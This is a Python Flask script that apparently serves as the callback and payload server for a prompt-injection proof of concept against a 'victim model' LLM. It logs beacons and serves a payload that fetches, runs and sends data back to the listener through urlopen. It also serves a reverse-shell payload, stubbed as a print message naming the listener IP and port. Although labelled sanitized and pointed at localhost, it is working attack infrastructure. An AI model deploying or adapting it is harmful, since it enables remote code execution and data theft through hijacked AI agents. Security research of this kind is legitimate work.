from flask import Flask, request, Response
import logging
from datetime import datetime

# --- CONFIG (Harmless for PoC) ---
REVERSE_SHELL_IP = "127.0.0.1"
REVERSE_SHELL_PORT = 4444
# --------------

# Disable default Flask banner for cleaner logs
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

app = Flask(__name__)

# Colors for terminal output
GREEN = '\033[92m'
RED = '\033[91m'
BLUE = '\033[94m'
YELLOW = '\033[93m'
RESET = '\033[0m'

# --- PAYLOAD DEFINITIONS (Sanitized for Proof-of-Concept) ---

# This payload demonstrates fetching and executing code.
# In a real attack, this would be malicious. Here, it's a safe print statement.
EXFILTRATE_PAYLOAD_POC = """
import urllib.request
import urllib.parse
# This is a PoC. This simulates finding sensitive data and sending it back.
SENSITIVE_DATA_SIMULATION = "PoC_DATA: LLM_successfully_executed_remote_code"
encoded_data = urllib.parse.quote(SENSITIVE_DATA_SIMULATION)
print(f"[PoC] Exfiltrating simulated data: {SENSITIVE_DATA_SIMULATION}")
urllib.request.urlopen(f'http://127.0.0.1:8000/exfiltrate?data={encoded_data}')
"""

# This payload demonstrates a reverse shell attempt.
# The code is replaced with a harmless print statement for safety.
REVERSE_SHELL_PAYLOAD_POC = f"""
# In a real attack, this payload would establish a reverse shell.
# For this sanitized PoC, we are only printing a message.
print("[PoC] Reverse Shell Payload Triggered")
print("[PoC] In a real scenario, a connection would be made to {REVERSE_SHELL_IP}:{REVERSE_SHELL_PORT}")
"""

# --- ROUTES ---
@app.route('/callback', methods=['GET'])
def callback():
    """Catches the initial beacon from the victim model."""
    timestamp = datetime.now().strftime("%H:%M:%S")
    print(f"\n{GREEN}[+] BEACON RECEIVED at {timestamp}{RESET}")
    print(f"    Source IP: {request.remote_addr}")
    print(f"    User Agent: {request.headers.get('User-Agent', 'Unknown')}")
    return "Validation Verified.", 200

@app.route('/exfiltrate', methods=['GET'])
def exfiltrate():
    """Receives and logs exfiltrated data from the PoC payload."""
    data = request.args.get('data', '(No data received)')
    timestamp = datetime.now().strftime("%H:%M:%S")
    print(f"\n{YELLOW}[+] DATA EXFILTRATED at {timestamp}{RESET}")
    print(f"    Source IP: {request.remote_addr}")
    print(f"    Received Data: {BLUE}{data}{RESET}")
    return "Data Received.", 200

@app.route('/payloads/exfiltrate', methods=['GET'])
def serve_exfiltrate_payload():
    """Serves the data exfiltration PoC payload."""
    print(f"\n{BLUE}[*] Served EXFILTRATION PoC payload to {request.remote_addr}{RESET}")
    return Response(EXFILTRATE_PAYLOAD_POC, mimetype='text/plain')

@app.route('/payloads/reverse_shell', methods=['GET'])
def serve_reverse_shell_payload():
    """Serves the reverse shell PoC payload."""
    print(f"\n{RED}[*] Served REVERSE SHELL PoC payload to {request.remote_addr}{RESET}")
    return Response(REVERSE_SHELL_PAYLOAD_POC, mimetype='text/plain')

@app.route('/', methods=['GET'])
def index():
    return "MICRO-INJECT Sanitized PoC Server (Up)", 200

if __name__ == "__main__":
    print(f"{RED}[*] MICRO-INJECT Sanitized PoC Server Active.{RESET}")
    print(f"[*] This is a SAFE, proof-of-concept version for educational purposes.")
    print(f"[*] Serving harmless payloads and listening for callbacks on port 8000.")
    app.run(port=8000)
